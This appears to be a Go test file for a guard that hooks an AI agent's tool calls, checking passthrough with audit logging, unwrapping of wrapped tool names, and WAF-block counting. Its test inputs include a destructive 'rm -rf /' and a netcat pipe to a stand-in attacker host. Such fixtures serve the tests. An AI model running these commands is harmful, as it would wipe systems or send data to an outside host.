package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

func TestUnwrapExecuteExtraToolAndPlatformRateLimitAttribution(t *testing.T) {
	g := New()
	wrapped, _ := json.Marshal(map[string]any{
		"tool_name": "mcp__browser__browser_navigate",
		"params":    map[string]string{"url": "https://target.example.com/admin"},
	})
	b, _, _ := g.Hooks().PreToolUse(context.Background(), "ExecuteExtraTool", wrapped)
	if b {
		t.Fatal("expected passthrough without interceptor")
	}
	entries := g.Audit()
	if len(entries) != 1 || entries[0].Tool != "mcp__browser__browser_navigate" {
		t.Fatalf("expected unwrapped inner tool name in audit, got %+v", entries)
	}

	// Platform 429 must not increment target-WAF "blocked" attribution.
	g.Hooks().PostToolUse(context.Background(), "Bash", []byte(`{}`), []byte(`{"error":"【ARTEX 平台限流】超出 QPS"}`), false)
	g.Hooks().PostToolUse(context.Background(), "WebFetch", []byte(`{}`), []byte(`HTTP 403 Forbidden by Cloudflare WAF`), false)
	attr := g.Attributions()
	if attr["blocked"] != 1 || attr["ok"] != 1 {
		t.Fatalf("expected blocked=1 ok=1 (excluding platform 429), got %+v", attr)
	}
}
